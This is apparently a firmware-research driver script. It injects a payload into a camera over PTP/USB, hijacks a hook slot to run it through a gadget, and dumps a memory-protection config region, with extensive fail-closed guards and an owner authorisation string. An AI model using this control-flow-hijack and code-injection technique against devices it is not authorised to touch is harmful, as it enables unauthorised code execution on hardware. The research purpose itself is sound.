#!/usr/bin/env python3
"""T-371 (XHF-605): the R12-ONLY generalized-read snapshot driver - FAIL-CLOSED.

One session, ONE one-shot read invocation under ONE go string
(OWNER-GO-T371-R12; the owner's fresh go for the R12-only CodeSentry config
read, pinned to the UNCHANGED T-367 payload code/example SHAs and this
driver's re-pin commit). The invocation: write the image (code + declared
table) via 0x1027 + readback-verify -> merged-gadget pop -> payload pop ->
capture output -> restore. The payload reads NOTHING outside its declared
table (descriptor full-word checked per entry; refusal on mismatch). This
round has no deref and no sequential dependency: its two entries are the
CodeSentry config [0x10015873, 0x100158A0) 45 B + alias [0x3F00F840,
0x3F00F850) 16 B (total 61 B). Table construction is NULL-hardened (the
T-367 R2 crash class): a VA whose L1 section is absent from the held map
refuses fail-closed before any camera traffic, never as a KeyError.

    python3 -I scripts/disassembly/t367_read_driver.py --self-test
    python3 -I scripts/disassembly/t367_read_driver.py --dry-run
    python3 -I scripts/disassembly/t367_read_driver.py --run --go OWNER-GO-T371-R12
"""
from __future__ import annotations
import argparse, hashlib, importlib.util, json, os, struct, sys, time
HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(HERE))
TOOL = os.path.join(REPO, "tools", "h12", "sidc-payload.py")
PAYLOAD_DIR = os.path.join(REPO, "build", "payloads")
SESSION_APPROVED = False
GO_REQUIRED = "OWNER-GO-T371-R12"  # T-371 R12-only: the owner's fresh go, pinned to the UNCHANGED payload code f0f7174b... + example 0efbf440... + this re-pin commit
TOOL_SHA = "5cc2c9b599256aa93c65bc50e3587faffae1132a6a37db01336ac8a4da8e2dc3"
REC_BASE = 0x40E4DF02; RECORD_HI = 0x400; ZP_HOOK_OFF = 0x124A; ZP_WORKER = 0x4005B8C4
MERGED_GADGET = 0x40002740; ZP_JPG = 0x3801
PLACE_OFF = 0x9FE; OUT_OFF = 0xBFE; INST_OFF = 0x100E
BUF_VA = 0x40E4EB00; BUF_OFF = BUF_VA - REC_BASE; COUNTER_SEED = 0x5A5A0000; OK = 0x2001
WRITE_SPANS = [(PLACE_OFF, PLACE_OFF + 336, "trampoline (unused this round, asserted)"),
               (OUT_OFF, OUT_OFF + 416, "output"), (INST_OFF, INST_OFF + 432, "read image (max, block-rounded 2026-12-08 per the T-368 delta: R9's padded image is exactly 432 B; the span limit was 428 and would refuse it)"),
               (ZP_HOOK_OFF, ZP_HOOK_OFF + 16, "hook")]
def _sha(b): return hashlib.sha256(b).hexdigest()
def _fail(msg, rc):
    print(f"T367 REFUSED/FAILED (fail-closed, rc {rc}): {msg}", flush=True); return rc
def _load_module():
    spec = importlib.util.spec_from_file_location("sidc_payload_mod", TOOL)
    mod = importlib.util.module_from_spec(spec); spec.loader.exec_module(mod); return mod
_L1MAP = json.loads(open(os.path.join(REPO, "research", "captures", "l1-map-complete.json")).read())
class TableConstructionRefused(ValueError):
    """Fail-closed refusal: no table entry is built from an unmapped VA.
    Raised instead of KeyError so a NULL/invalid VA is reported as a readable
    refusal before any camera traffic, never as a host-side crash.
    """
def desc_for(va):
    if not isinstance(va, int) or isinstance(va, bool) or va < 0 or va > 0xFFFFFFFF:
        raise TableConstructionRefused(f"REFUSED table construction: VA {va!r} is not a 32-bit integer VA; no table entry built (fail-closed, before any camera traffic)")
    if va == 0:
        raise TableConstructionRefused("REFUSED table construction: NULL VA 0x00000000 has no L1 section (section index 0x0 absent from the held map research/captures/l1-map-complete.json); no table entry built (fail-closed, before any camera traffic)")
    idx = (va >> 20) & 0xFFF
    key = hex(idx)
    if key not in _L1MAP:
        raise TableConstructionRefused(f"REFUSED table construction: VA 0x{va:08X} section index {key} absent from the held L1 map research/captures/l1-map-complete.json; no table entry built (fail-closed, before any camera traffic)")
    return int(_L1MAP[key])
def make_table(entries):
    """Pack the payload table (header + entries + terminator), validating every VA.
    Every entry VA must be mapped in the held L1 map and its stored descriptor
    must equal desc_for(VA) (full-word checked); otherwise raise
    TableConstructionRefused. A NULL/invalid/unmapped VA is a readable
    fail-closed refusal, never a KeyError.
    """
    if not entries:
        raise TableConstructionRefused("REFUSED table construction: no entries (fail-closed, before any camera traffic)")
    if len(entries) > 3:
        raise TableConstructionRefused(f"REFUSED table construction: {len(entries)} entries exceed the payload 3-entry maximum (fail-closed, before any camera traffic)")
    total = 0
    for b, l, d in entries:
        expected = desc_for(b)
        if not isinstance(l, int) or isinstance(l, bool) or l <= 0:
            raise TableConstructionRefused(f"REFUSED table construction: entry VA 0x{b:08X} has invalid length {l!r} (fail-closed, before any camera traffic)")
        if not isinstance(d, int) or isinstance(d, bool) or expected != d:
            raise TableConstructionRefused(f"REFUSED table construction: descriptor mismatch for VA 0x{b:08X} (stored {d!r} != held 0x{expected:08X}); no table entry built (fail-closed, before any camera traffic)")
        total += l
    if total > 352:
        raise TableConstructionRefused(f"REFUSED table construction: {total}B exceeds the 352B per-round budget (fail-closed, before any camera traffic)")
    table = struct.pack("<3I", 0x52475431, len(entries), total)
    for b, l, d in entries: table += struct.pack("<3I", b, l, d)
    table += struct.pack("<3I", 0, 0, 0)
    return table, total
def make_image(code, table, table_va):
    """Pack code + gap + table at table_va and pad to a 16-B multiple.
    Refuses fail-closed if table_va overlaps the code or is not a 32-bit VA.
    """
    if not isinstance(table_va, int) or isinstance(table_va, bool) or table_va < 0 or table_va > 0xFFFFFFFF:
        raise TableConstructionRefused(f"REFUSED image construction: table_va {table_va!r} is not a 32-bit integer VA (fail-closed, before any camera traffic)")
    gap = table_va - 0x40E4EF10 - len(code)
    if gap < 0:
        raise TableConstructionRefused(f"REFUSED image construction: table_va 0x{table_va:08X} overlaps the code (gap {gap}) (fail-closed, before any camera traffic)")
    img = bytes(code) + b"\x00" * gap + bytes(table)
    img += b"\x00" * ((-len(img)) % 16)
    return img
def split_ranges():
    """R12-ONLY rounds -> list of per-round entry lists (<=3 entries, <=352B each)."""
    return [[(0x10015873, 45, desc_for(0x10015873)), (0x3F00F840, 16, desc_for(0x3F00F840))]]
def self_test() -> int:
    self_test_total = [0]
    fails = [0]
    def chk(name, ok):
        self_test_total[0] += 1
        print(("PASS " if ok else "FAIL ") + name)
        if not ok: fails[0] += 1
    chk("tool hash", _sha(open(TOOL, "rb").read()) == TOOL_SHA)
    chk("go string", GO_REQUIRED == "OWNER-GO-T371-R12")
    chk("offsets above no-write zone", all(o >= RECORD_HI for o in (PLACE_OFF, OUT_OFF, INST_OFF, ZP_HOOK_OFF, BUF_OFF)))
    chk("spans within window", all(lo >= RECORD_HI and hi <= 0x10000 for lo, hi, _ in WRITE_SPANS))
    rounds = split_ranges()
    tot_bytes = sum(l for r in rounds for _, l, _ in r)
    chk("round count 1 (R12-only, no deref)", len(rounds) == 1)
    chk("total bytes 61 (MMIO status/hit excluded)", tot_bytes == 61)
    chk("every round <=3 entries and <=352B", all(len(r) <= 3 and sum(l for _, l, _ in r) <= 352 for r in rounds if r))
    chk("R12 entries exact (CodeSentry 45B + alias 16B)", rounds == [[(0x10015873, 45, desc_for(0x10015873)), (0x3F00F840, 16, desc_for(0x3F00F840))]])
    chk("descriptor classes from held L1 map (MMIO 0x10010417, alias L2-ptr 0x3F006401)", desc_for(0x10015873) == 0x10010417 and desc_for(0x3F00F840) == 0x3F006401)
    def _refuses_cleanly(fn, *args):
        try:
            fn(*args)
        except TableConstructionRefused as e:
            msg = str(e)
            return "REFUSED" in msg and "fail-closed" in msg and "before any camera traffic" in msg and len(msg) > 40
        except KeyError:
            return False
        except Exception:
            return False
        return False
    chk("desc_for(NULL 0x0) refuses fail-closed (never KeyError)", _refuses_cleanly(desc_for, 0))
    chk("desc_for(unmapped VA 0x20000000) refuses fail-closed (never KeyError)", _refuses_cleanly(desc_for, 0x20000000))
    chk("make_table refuses NULL entry fail-closed (never KeyError)", _refuses_cleanly(make_table, [(0, 4, 0)]))
    man = json.loads(open(os.path.join(PAYLOAD_DIR, "t367_manifest.json")).read())
    code = open(os.path.join(PAYLOAD_DIR, "t367_read_code.bin"), "rb").read()
    chk("code SHA pinned", _sha(code) == man["code_sha"] and len(code) == man["code_len"])
    chk("image lengths are 16B multiples (wr_blocks class)", man["example_len"] % 16 == 0)
    chk("image fits block-rounded span", man["example_len"] <= 432)
    table, total = make_table(rounds[0])
    chk("table 48B (12 + 2*12 + 12) and total 61B", len(table) == 48 and total == 61)
    chk("table terminator is zero word", table[36:] == b"\x00" * 12)
    TABLE_VA = int(man["table_va"], 16)
    chk("code tail == table_va (no gap/overlap, table @ 0x40e4f068)", TABLE_VA == 0x40E4EF10 + len(code) and len(code) == 344)
    img = make_image(code, table, TABLE_VA)
    chk("single-round image 400B (344 code + 48 table = 392, pad -> 400)", len(img) == 400)
    chk("single-round image is 16B multiple and <=432 span", len(img) % 16 == 0 and len(img) <= 432)
    chk("image layout: code prefix + table at table_va", img[:len(code)] == bytes(code) and img[TABLE_VA - 0x40E4EF10:TABLE_VA - 0x40E4EF10 + len(table)] == table)
    print(f"self-test: {self_test_total[0] - fails[0]}/{self_test_total[0]} pass")
    return 0 if fails[0] == 0 else 1
def dry_run() -> int:
    print("DRY: 1 invocation (R12 CodeSentry config: [0x10015873,0x100158A0) 45B + alias [0x3F00F840,0x3F00F850) 16B)")
    print("     single: write image+table (400B: 344 code + 48 table @ table_va) -> gadget pop -> payload pop -> capture -> restore")
    print("     MMIO INCLUDED (cited firmware readers): region base/size/masks/enable [0x10015873,0x100158A0) + alias [0x3F00F840,0x3F00F850)")
    print("     MMIO EXCLUDED: status/ack [0x10015800] + companion + hit addr/info (no side-effect-free citation; fence needs regions only)")
    print("     table construction is NULL-hardened: desc_for refuses fail-closed before any camera traffic if a VA's L1 section is absent (never KeyError)")
    return 0
def main() -> int:
    global SESSION_APPROVED
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--run", action="store_true"); ap.add_argument("--go", default="")
    ap.add_argument("--self-test", action="store_true"); ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()
    if args.self_test: return self_test()
    if args.dry_run: return dry_run()
    if not args.run:
        print(__doc__); print("PLAN ONLY - no live run."); return 0
    if args.go != GO_REQUIRED: return _fail("--go does not match the snapshot go string; nothing sent", 2)
    mod = _load_module()
    if _sha(open(TOOL, "rb").read()) != TOOL_SHA: return _fail("tool hash mismatch; nothing sent", 2)
    man = json.loads(open(os.path.join(PAYLOAD_DIR, "t367_manifest.json")).read())
    code = open(os.path.join(PAYLOAD_DIR, "t367_read_code.bin"), "rb").read()
    if _sha(code) != man["code_sha"]: return _fail("read code SHA pin mismatch; nothing sent", 2)
    TABLE_VA = int(man["table_va"], 16)
    # Build the single round BEFORE any camera traffic: a NULL/unmapped VA must
    # refuse here, host-side, never as a KeyError crash after reconnect.
    try:
        rounds = split_ranges()
    except TableConstructionRefused as e:
        return _fail(f"table construction refused before any camera traffic (nothing sent): {e}", 2)
    if len(rounds) != 1:
        return _fail(f"expected 1 R12-only round, got {len(rounds)}; nothing sent", 2)
    try:
        make_table(rounds[0])
    except TableConstructionRefused as e:
        return _fail(f"table construction refused before any camera traffic (nothing sent): {e}", 2)
    writer = mod._load_writer()
    link = mod.Link(factory=writer.PtpUsb, port_reset=mod._usb_port_reset, log_fn=print)
    SESSION_APPROVED = True
    ZP_OFF = mod.ZP_HOOK_OFF; io = mod._ZpLinkIO(link)
    def rd(off):
        code_, params = link.read16(off)
        if code_ != OK or params is None or len(params) < 5: return None
        return [int(w) & 0xFFFFFFFF for w in params[1:5]]
    def wr(off, words):
        if off < RECORD_HI or off + 4*len(words) > 0x10000: raise RuntimeError(f"refusing write off {off:#x}")
        if not any(lo <= off and off + 4*len(words) <= hi for lo, hi, _ in WRITE_SPANS):
            raise RuntimeError(f"refusing write off {off:#x} outside cited spans")
        code_, _ = link.write16(off, list(words)); return code_ == OK
    def wr_blocks(off, data):
        if len(data) % 16: raise RuntimeError("image length not multiple of 16")
        for i in range(len(data)//16):
            words = list(struct.unpack("<4I", data[16*i:16*i+16]))
            if not wr(off+16*i, words) or rd(off+16*i) != words: return False
        return True
    def read_data(nbytes):
        out = b""
        for i in range((nbytes+15)//16):
            blk = rd(BUF_OFF + 0x40 + 16*i)
            if blk is None: return None
            out += struct.pack("<4I", *blk)
        return out[:nbytes]
    guarded_at = [None]
    def guard(): return mod.brn_guard(io, print)
    def arm(target, expect0):
        if guarded_at[0] is not None and io.generation() != guarded_at[0]:
            if expect0 != ZP_WORKER:
                print("BRN GUARD: reconnect with slot armed -> restoring"); mod._zp_restore(io, print); return False
            if not guard(): print("BRN GUARD: refused after reconnect"); return False
            guarded_at[0] = io.generation()
        blk = rd(ZP_OFF)
        if blk is None: return False
        if io.generation() != guarded_at[0]: print("BRN GUARD: reconnect during arm read"); return False
        if blk[0] != expect0 or blk[1] != 0 or blk[2] != 0: print(f"slot baseline unexpected {[hex(w) for w in blk]}"); return False
        words = [target, blk[1], blk[2], blk[3]]
        if not wr(ZP_OFF, words) or rd(ZP_OFF) != words: print(f"ARM {target:#x} FAIL"); return False
        if io.generation() != guarded_at[0]:
            print("BRN GUARD: reconnect during arm write -> restore + stop"); mod._zp_restore(io, print); return False
        return True
    def jpg_handle():
        code_, _p, data = io.cmd_data(0x1007, [0x00010001, 0x3800, 0]); handles = []
        if code_ == OK: handles, _how = mod._go_parse_handles(data)
        if not handles:
            code_, _p, data = io.cmd_data(0x1007, [0x00010001, 0, 0])
            if code_ != OK: return None
            handles, _how = mod._go_parse_handles(data)
        for cand in sorted(handles):
            code_, _p, odata = io.cmd_data(0x1008, [cand])
            if code_ == OK and len(odata) >= 6 and struct.unpack("<H", odata[4:6])[0] == ZP_JPG: return cand
        return None
    def restore_and_verify():
        ok, back = mod._zp_restore(io, print)
        print("RESTORE+VERIFY: " + ("PASS" if ok else "FAIL")); return ok
    snap_path = os.path.join(REPO, "build", "t367-snapshot.bin")
    prov = {"rounds": [], "ranges": []}
    try:
        link.reconnect("the T-367 snapshot round: open a session")
        guarded_at[0] = io.generation()
        if not guard(): return _fail("the .brn guard refused; nothing written", 1)
        chosen = jpg_handle()
        if chosen is None: return _fail("no JPG handle", 3)
        snap = open(snap_path, "wb")
        for ri, entries in enumerate(rounds, 1):
            # R12-only: no deref, no None placeholder. Table/image construction
            # is NULL-hardened (make_table -> desc_for): an unmapped VA refuses
            # here, host-side, before any write for this round (never KeyError).
            try:
                table, total = make_table(entries)
                img = make_image(code, table, TABLE_VA)
            except TableConstructionRefused as e:
                return _fail(f"R{ri} table construction refused before any write: {e}", 2)
            if len(img) > 432: return _fail(f"R{ri} image {len(img)}B exceeds span", 2)  # T-368 delta: the proven span is 432 B (the block-rounded end)
            if not wr_blocks(INST_OFF, img): return _fail(f"R{ri} image write failed", 3)
            print(f"R{ri}: wrote image {len(img)}B (entries {len(entries)}, {total}B) + readback PASS")
            code_, _p, _d = io.cmd_data(0x1008, [chosen])
            if code_ != OK: return _fail(f"R{ri} warm-up -> {code_:#06x}", 3)
            if not arm(MERGED_GADGET, ZP_WORKER): return _fail(f"R{ri} gadget arm failed", 1)
            code_, _p, _d = io.cmd_data(0x1008, [chosen])
            if code_ != OK: restore_and_verify(); return _fail(f"R{ri} gadget trigger -> {code_:#06x}", 3)
            if not restore_and_verify(): return _fail(f"R{ri} gadget restore failed", 1)
            blk = rd(BUF_OFF + 0x20)
            if blk is None: return _fail(f"R{ri} counter read failed", 3)
            # Seed the counter AND CLEAR the status/count words (+0x24/+0x28/+0x2C): the
            # payload writes status=1 LAST on this round's own success path and never reads
            # these words, so clearing them is inert to the payload while making a stale
            # prior-round success block unrepresentable.
            seeded = [COUNTER_SEED, 0, 0, 0]
            if not wr(BUF_OFF + 0x20, seeded) or rd(BUF_OFF + 0x20) != seeded: return _fail(f"R{ri} seed failed", 3)
            if not arm(0x40E4EF10, ZP_WORKER): return _fail(f"R{ri} payload arm failed", 1)
            code_, _p, _d = io.cmd_data(0x1008, [chosen])
            if code_ != OK: restore_and_verify(); return _fail(f"R{ri} payload trigger -> {code_:#06x}", 3)
            # The payload's status is at [0x40E4EB00 + 0x24] = the word at BUF_OFF + 0x24,
            # which is word index 1 of the 16-B block at BUF_OFF + 0x20.
            # (The driver was previously reading BUF_OFF's block and indexing [3] — the WRONG
            # address, reading untouched memory; the payload writes its layout at +0x18..+0x38.)
            _st_blk = rd(BUF_OFF + 0x20)
            _ctr = _st_blk[0] if _st_blk is not None else None
            _status = _st_blk[1] if _st_blk is not None else None
            _count = _st_blk[2] if _st_blk is not None else None
            # Acceptance requires ALL of: the payload entered this round (the counter
            # advanced past the seed), the success status, and the payload's own byte
            # count == the declared total. The status word was cleared at seed time, so
            # a stale prior-round success cannot read as fresh.
            if _status != 1 or _ctr == COUNTER_SEED or _count != total:
                restore_and_verify()
                _st = "unreadable" if _status is None else f"{_status:#x}"
                _c = "?" if _ctr is None else f"{_ctr:#x}"
                _n = "?" if _count is None else f"{_count:#x}"
                print(f"R{ri} REFUSED/STALE (status {_st}, counter {_c}, count {_n}) - stopping (INCONCLUSIVE)")
                if _st_blk is not None:
                    print(f"  R{ri} block@+0x20: {[f'{w:#010x}' for w in _st_blk]}")
                return 3
            data = read_data(total)
            if data is None: restore_and_verify(); return _fail(f"R{ri} capture failed", 3)
            snap.write(data); snap.flush()
            if not restore_and_verify(): return _fail(f"R{ri} restore failed", 1)
            prov["rounds"].append({"round": ri, "entries": [[hex(b), l, hex(d)] for b, l, d in entries], "status": 1, "sha": _sha(data)})
            print(f"R{ri}: CAPTURED {total}B status=1 sha={_sha(data)[:16]}...")
        snap.close()
        json.dump(prov, open(os.path.join(REPO, "build", "t367-snapshot-provenance.json"), "w"), indent=1)
        print(f"SNAPSHOT COMPLETE: {prov['rounds'].__len__()} rounds, snapshot at {snap_path}")
        print("REMINDER: power-cycle to clear. Nothing stays armed (hook restored each round).")
        return 0
    finally:
        SESSION_APPROVED = False
        try: link.close()
        except Exception: pass

if __name__ == "__main__":
    sys.exit(main())
